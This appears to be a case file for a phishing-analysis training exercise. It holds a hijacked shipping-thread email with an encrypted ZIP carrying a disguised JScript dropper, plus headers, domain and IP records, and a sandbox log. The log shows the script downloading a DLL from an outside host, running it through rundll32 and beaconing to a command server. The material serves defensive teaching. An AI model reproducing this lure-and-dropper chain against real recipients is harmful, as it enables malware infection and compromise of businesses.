import type { PhishCase } from "../types";

export const case_: PhishCase = {
  id: "container-booking-reply",
  title: "Container booking reply",
  channel: "email",
  level: "advanced",
  company: "globallogis",
  brief:
    "k.schmidt (Operations) reported a reply in a booking thread with Nordhavn Shipping at 09:41. He has not opened the attachment. " +
    "Work the report: decide what it is, flag what supports your decision and choose the response.",
  artifact: {
    kind: "email",
    folder: "Reported",
    fromName: "Marta Lindholm",
    fromAddress: "office@brunvik-atelier.no",
    fromSpot: "s1",
    to: "k.schmidt@globallogis.de",
    date: "Tue 08/12/2026 09:26",
    dateSpot: "s3",
    subject: "RE: Booking 48817 - customs documents for container NHSU 4471882",
    subjectSpot: "s2",
    clientBanners: [
      { spot: "s4", text: "[EXTERNAL] This email originated outside GlobalLogis. Be careful with links and attachments." },
      { spot: "s5", text: "You don't often get email from office@brunvik-atelier.no. Learn why this is important" },
    ],
    body: [
      { t: "p", inl: [{ t: "spot", spot: "s6", text: "Hello," }] },
      { t: "p", inl: [{ t: "spot", spot: "s7", text: "Please find attached the updated documents as discussed." }] },
      { t: "p", inl: ["The archive is protected, password: ", { t: "spot", spot: "s8", text: "4471", bold: true }] },
      { t: "p", inl: [{ t: "spot", spot: "s9", text: "Thank you" }] },
      { t: "p", inl: [{ t: "spot", spot: "s10", text: "Marta" }] },
      { t: "hr" },
      { t: "small", inl: [{ t: "spot", spot: "s11", text: "From: Klaus Schmidt <k.schmidt@globallogis.de>" }] },
      { t: "small", inl: [{ t: "spot", spot: "s12", text: "Sent: Thursday, 16 October 2026 14:02" }] },
      { t: "small", inl: ["To: Marta Lindholm <m.lindholm@nordhavn-shipping.dk>"] },
      { t: "small", inl: ["Subject: RE: Booking 48817 - customs documents for container NHSU 4471882"] },
      { t: "p", inl: [
        "Hi Marta, ",
        { t: "spot", spot: "s13", text: "thanks. We will collect the container at Hamburg CTA on 21 October. Could you send the customs release (MRN) once you have it?" },
        " Best regards, Klaus",
      ] },
      { t: "small", inl: [{ t: "spot", spot: "s14", text: "Klaus Schmidt | Operations | GlobalLogis Distribution SA | Frankfurt am Main" }] },
      { t: "hr" },
      { t: "small", inl: [{ t: "spot", spot: "s15", text: "From: Marta Lindholm <m.lindholm@nordhavn-shipping.dk>" }] },
      { t: "small", inl: ["Sent: Thursday, 16 October 2026 11:47"] },
      { t: "small", inl: ["To: Klaus Schmidt <k.schmidt@globallogis.de>"] },
      { t: "small", inl: ["Subject: Booking 48817 - customs documents for container NHSU 4471882"] },
      { t: "p", inl: [{ t: "spot", spot: "s16", text: "Dear Klaus," }] },
      { t: "p", inl: [
        "The booking 48817 for container NHSU 4471882 is confirmed on vessel NORDIC ARROW, ETA Hamburg 20 October. Please find the bill of lading attached. ",
        "I will share the customs documents as soon as we receive them from the broker.",
      ] },
      { t: "small", inl: [{ t: "spot", spot: "s17", text: "Med venlig hilsen / Kind regards, Marta Lindholm, Export Coordinator, Nordhavn Shipping A/S, Esbjerg, Denmark, +45 75 12 40 88" }] },
    ],
    attachments: [
      {
        spot: "a1",
        name: "Booking_48817_docs.zip",
        size: "41 KB",
        mime: "application/zip",
        sha256: "ce4ca271e1370af6548190ba9debfb6ede575cd68c84c152202b6ee8b35a8238",
        analysis: {
          magic: "Zip archive, encrypted (ZipCrypto), 1 entry",
          details: [
            "Encrypted entry: without the password the mail gateway cannot open the archive, so the entry was neither scanned nor detonated.",
            "The password in the message body (4471) opens the archive.",
            "Entry: Booking_48817_docs.pdf.js (38.6 KB), Windows Script Host JScript, SHA-256 2570e299de2034d5548944205430095eae42b22f9c74612544df9dc7afb323a3",
            "Windows hides known extensions by default, so Explorer shows the entry as 'Booking_48817_docs.pdf'.",
            "Script is obfuscated: rotated string array, 31 KB encoded blob passed to eval().",
            "Decoded strings: WScript.Shell, MSXML2.ServerXMLHTTP, http://203.0.113.86/gate/q8.dat, rundll32.exe",
            "Inner script hash first seen 2026-12-08 07:55 UTC; Kestrel: malicious; Arclight, Vigilo, Northwatch, Bastion: unknown.",
          ],
          sandbox: [
            "explorer.exe > wscript.exe \"C:\\Users\\sandbox\\Downloads\\Booking_48817_docs\\Booking_48817_docs.pdf.js\"",
            "wscript.exe GET http://203.0.113.86/gate/q8.dat (HTTP 200, 412 KB, PE32+ DLL)",
            "File written: C:\\Users\\sandbox\\AppData\\Local\\Temp\\q8.dat, SHA-256 e8345de597640b8406ebb261bf4b9756c0c412f3189d172ef41783305b10b9c6",
            "wscript.exe > rundll32.exe C:\\Users\\sandbox\\AppData\\Local\\Temp\\q8.dat,DllRegisterServer",
            "rundll32.exe connects to 203.0.113.87:2222 over TLS every 60 seconds.",
            "No PDF is ever opened or shown to the user.",
          ],
        },
      },
    ],
    headerSpots: [
      { spot: "h1", header: "From", match: "Marta Lindholm <office@brunvik-atelier.no>" },
      { spot: "h2", header: "Received", match: "mx.brunvik-atelier.no (203.0.113.78)" },
      { spot: "h3", header: "In-Reply-To", match: "FR2P281MB2934" },
      { spot: "h4", header: "Return-Path", match: "office@brunvik-atelier.no" },
      { spot: "h5", header: "X-MS-Exchange-AtpMessageProperties", match: "SA|SL" },
      { spot: "h6", header: "DKIM-Signature", match: "d=brunvik-atelier.no" },
    ],
    reportedBy: "k.schmidt@globallogis.de via the Report button in the mail client, Tue 08/12/2026 09:41",
    rawHeaders: `Received: from FR2P281MB2934.DEUP281.PROD.OUTLOOK.COM (::1) by
 FR3P281MB1708.DEUP281.PROD.OUTLOOK.COM with HTTPS; Tue, 8 Dec 2026 08:26:09
 +0000
Received: from FR4P281CA0233.DEUP281.PROD.OUTLOOK.COM (2603:10a6:d10:e9::13)
 by FR2P281MB2934.DEUP281.PROD.OUTLOOK.COM (2603:10a6:d10:4f::8) with
 Microsoft SMTP Server (version=TLS1_2,
 cipher=TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384) id 15.20.8293.22; Tue, 8 Dec
 2026 08:26:08 +0000
Received: from FR1PEPF00000F7A.DEUP281.PROD.OUTLOOK.COM
 (2603:10a6:d10:e9:cafe::41) by FR4P281CA0233.outlook.office365.com
 (2603:10a6:d10:e9::13) with Microsoft SMTP Server (version=TLS1_3,
 cipher=TLS_AES_256_GCM_SHA384) id 15.20.8293.22 via Frontend Transport; Tue,
 8 Dec 2026 08:26:08 +0000
Received: from mx.brunvik-atelier.no (203.0.113.78) by
 FR1PEPF00000F7A.mail.protection.outlook.com (10.167.240.29) with Microsoft
 SMTP Server (version=TLS1_2, cipher=TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384) id
 15.20.8293.22 via Frontend Transport; Tue, 8 Dec 2026 08:26:07 +0000
Received: from [203.0.113.93] (unknown [203.0.113.93])
	by mx.brunvik-atelier.no (Postfix) with ESMTPSA id 4dR2Kq6vWbz1xYt
	for <k.schmidt@globallogis.de>; Tue,  8 Dec 2026 09:26:04 +0100 (CET)
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed; d=brunvik-atelier.no;
	s=mail; t=1796718362;
	h=From:To:Subject:Date:In-Reply-To:References:MIME-Version:Content-Type;
	bh=3nVq8Lk0ZpT2xRw6YcB1mJf9sHd4oUa7eGiKt5NrQ2E=;
	b=Kp4wRz8NcT1vYbQ6mL0sXa3hJf7GdUe2oIk9WtPq5VnBy3ZrCx8MsAe1LjDu6Fh
	 Tg0RyKc4NwBm7QpLs2JsAd5ZfUx9IoHe3DrGv8Ry1Hm6Vc
From: Marta Lindholm <office@brunvik-atelier.no>
To: Klaus Schmidt <k.schmidt@globallogis.de>
Subject: RE: Booking 48817 - customs documents for container NHSU 4471882
Thread-Topic: Booking 48817 - customs documents for container NHSU 4471882
Thread-Index: AdtAk3c2ZbV0e1JkQ1y8bH4n7Fq2wAAB4kPQ
Date: Tue, 8 Dec 2026 09:26:02 +0100
Message-ID: <20261208092602.4dR2Kq6vWbz1xYt@brunvik-atelier.no>
In-Reply-To:
 <FR2P281MB2934A1C77E1F0D4B7B32E6D9F1182@FR2P281MB2934.DEUP281.PROD.OUTLOOK.COM>
References:
 <AS8PR04MB8812C2F71A0D3E44B1F7A0E5DD3E2@AS8PR04MB8812.eurprd04.prod.outlook.com>
 <FR2P281MB2934A1C77E1F0D4B7B32E6D9F1182@FR2P281MB2934.DEUP281.PROD.OUTLOOK.COM>
MIME-Version: 1.0
Content-Type: multipart/mixed;
	boundary="----=_Part_8812_1180373445.1796718362"
Return-Path: office@brunvik-atelier.no
X-MS-Exchange-Organization-ExpirationStartTime: 08 Dec 2026 08:26:08.0411
 (UTC)
X-MS-Exchange-Organization-ExpirationStartTimeReason: OriginalSubmit
X-MS-Exchange-Organization-ExpirationInterval: 1:00:00:00.0000000
X-MS-Exchange-Organization-ExpirationIntervalReason: OriginalSubmit
X-MS-Exchange-Organization-Network-Message-Id:
 3c9a71e2-58f0-4b17-1e44-08dd17acd8a1
X-EOPAttributedMessage: 0
X-EOPTenantAttributedMessage: 062738da-ff32-4310-817a-678429717760:0
X-MS-Exchange-Organization-MessageDirectionality: Incoming
X-MS-PublicTrafficType: Email
X-MS-TrafficTypeDiagnostic:
 FR1PEPF00000F7A:EE_|FR2P281MB2934:EE_|FR3P281MB1708:EE_
X-MS-Exchange-Organization-AuthSource:
 FR1PEPF00000F7A.DEUP281.PROD.OUTLOOK.COM
X-MS-Exchange-Organization-AuthAs: Anonymous
X-MS-Office365-Filtering-Correlation-Id: 3c9a71e2-58f0-4b17-1e44-08dd17acd8a1
X-MS-Exchange-AtpMessageProperties: SA|SL
X-MS-Exchange-Organization-SCL: 1
X-Microsoft-Antispam: BCL:0;ARA:13230040|82310400026|376014|61400799027;
X-Forefront-Antispam-Report:
 CIP:203.0.113.78;CTRY:NO;LANG:en;SCL:1;SRV:;IPV:NLI;SFV:NSPM;H:mx.brunvik-atelier.no;PTR:mx.brunvik-atelier.no;CAT:NONE;SFS:(13230040)(82310400026)(376014)(61400799027);DIR:INB;
X-MS-Exchange-CrossTenant-OriginalArrivalTime: 08 Dec 2026 08:26:07.8820
 (UTC)
X-MS-Exchange-CrossTenant-Network-Message-Id: 3c9a71e2-58f0-4b17-1e44-08dd17acd8a1
X-MS-Exchange-CrossTenant-Id: 062738da-ff32-4310-817a-678429717760
X-MS-Exchange-CrossTenant-AuthSource:
 FR1PEPF00000F7A.DEUP281.PROD.OUTLOOK.COM
X-MS-Exchange-CrossTenant-AuthAs: Anonymous
X-MS-Exchange-CrossTenant-FromEntityHeader: Internet
X-MS-Exchange-Transport-CrossTenantHeadersStamped: FR2P281MB2934
X-MS-Exchange-Transport-EndToEndLatency: 00:00:02.0412207
X-MS-Exchange-Processed-By-BccFoldering: 15.20.8293.020
X-Microsoft-Antispam-Mailbox-Delivery:
 ucf:0;jmr:0;auth:0;dest:I;ENG:(910001)(944506478)(944626604)(920097)(930097)(3100021)(140003);`,
  },
  tools: {
    urls: [
      {
        url: "http://203.0.113.86/gate/q8.dat",
        finalUrl: "http://203.0.113.86/gate/q8.dat",
        finalTitle: "(binary download, 412 KB)",
        httpRequests: [
          { method: "GET", url: "http://203.0.113.86/gate/q8.dat", status: 404, note: "Sandbox browser user agent (Chrome on Windows): text/html, 162 bytes, nginx error page" },
          { method: "GET", url: "http://203.0.113.86/gate/q8.dat", status: 200, note: "Replayed with the script's user agent (Mozilla/4.0 (compatible; Win32; WinHttp.WinHttpRequest.5)): application/octet-stream, 412 KB, MZ header, PE32+ DLL, SHA-256 e8345de597640b8406ebb261bf4b9756c0c412f3189d172ef41783305b10b9c6" },
        ],
        screenshotNote: "No page rendered. The address was found only inside the decoded script. A browser request gets a 404 error page; the script's own request gets a 412 KB DLL.",
      },
    ],
    domains: [
      {
        domain: "brunvik-atelier.no",
        registered: "2014-04-09",
        registrar: "Domeneshop AS",
        registrant: "Brunvik Atelier AS",
        nameServers: ["ns1.hyp.net", "ns2.hyp.net", "ns3.hyp.net"],
        mx: ["10 mx.brunvik-atelier.no"],
        spf: "v=spf1 a mx ip4:203.0.113.78 -all",
        dmarc: "v=DMARC1; p=none; rua=mailto:post@brunvik-atelier.no",
        dkim: [{ selector: "mail", record: "v=DKIM1; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAr4Kp8Wz2Nc1Tv6Yb9Qm0Lx3Ja7Gf2Ue5Ik8Wt1Pq4Vn7By0Zr3Cx6Ms9Ae2Lj5Du8Fh1Tg4Ry7Kc0Nw3Bm6Qp9Ls2Js5Ad8Zf1Ux4Io7He0DrIDAQAB" }],
        a: ["203.0.113.78"],
        asn: "AS64521 (Fjordline Hosting AS, NO)",
        reputation: [
          { engine: "Arclight", verdict: "clean" },
          { engine: "Vigilo", verdict: "suspicious", note: "Abuse reports on 2026-12-07: replies to old third-party threads with encrypted ZIP attachments" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "clean" },
          { engine: "Bastion", verdict: "clean" },
        ],
        categories: ["Arts and crafts", "Small business"],
        cert: {
          issuer: "Let's Encrypt R11",
          subject: "CN=brunvik-atelier.no",
          san: ["brunvik-atelier.no", "www.brunvik-atelier.no", "mx.brunvik-atelier.no"],
          notBefore: "2026-10-21",
          notAfter: "2027-01-19",
          ctFirstSeen: "2026-10-21",
        },
      },
      {
        domain: "nordhavn-shipping.dk",
        registered: "2006-01-17",
        registrar: "One.com A/S",
        registrant: "Nordhavn Shipping A/S",
        nameServers: ["ns01.one.com", "ns02.one.com"],
        mx: ["0 nordhavn-shipping-dk.mail.protection.outlook.com"],
        spf: "v=spf1 include:spf.protection.outlook.com -all",
        dmarc: "v=DMARC1; p=quarantine; rua=mailto:dmarc@nordhavn-shipping.dk",
        a: ["198.51.100.45"],
        asn: "AS64526 (Nordic Web Hosting ApS, DK)",
        reputation: [
          { engine: "Arclight", verdict: "clean" },
          { engine: "Vigilo", verdict: "clean" },
          { engine: "Northwatch", verdict: "clean" },
          { engine: "Kestrel", verdict: "clean" },
          { engine: "Bastion", verdict: "clean" },
        ],
        categories: ["Shipping and logistics"],
      },
    ],
    ips: [
      {
        ip: "203.0.113.78",
        asn: "AS64521 (Fjordline Hosting AS)",
        country: "Norway",
        rdns: "mx.brunvik-atelier.no",
        reputation: [
          { engine: "Arclight", verdict: "unrated" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "suspicious", note: "Outbound mail volume spike on 2026-12-07 and 2026-12-08" },
          { engine: "Kestrel", verdict: "unrated" },
          { engine: "Bastion", verdict: "clean" },
        ],
      },
      {
        ip: "203.0.113.93",
        asn: "AS64523 (Lintas Residential Broadband)",
        country: "Indonesia",
        reputation: [
          { engine: "Arclight", verdict: "suspicious", note: "Residential proxy; authenticated SMTP to many unrelated mail servers" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "unrated" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
      {
        ip: "203.0.113.86",
        asn: "AS64522 (Coldharbor Servers EOOD)",
        country: "Bulgaria",
        reputation: [
          { engine: "Arclight", verdict: "malicious", note: "Serves DLL files on /gate/ paths to script user agents since 2026-12-07" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "suspicious" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
      {
        ip: "203.0.113.87",
        asn: "AS64522 (Coldharbor Servers EOOD)",
        country: "Bulgaria",
        reputation: [
          { engine: "Arclight", verdict: "malicious", note: "TLS on port 2222 with a self-signed certificate; contacted every 60 s by samples run in sandboxes" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "suspicious" },
          { engine: "Kestrel", verdict: "malicious" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
    ],
    messageTrace: {
      recipients: 1,
      delivered: 1,
      clicked: 0,
      note: "Only k.schmidt received mail from brunvik-atelier.no in the last 90 days. The last message in this thread came from m.lindholm@nordhavn-shipping.dk on 16 October 2026. No proxy request to 203.0.113.86 from any GlobalLogis host.",
    },
  },
  skills: ["Thread hijacking", "Display name versus address", "Password-protected archives", "Hidden double extensions", "Reading In-Reply-To and References"],
};
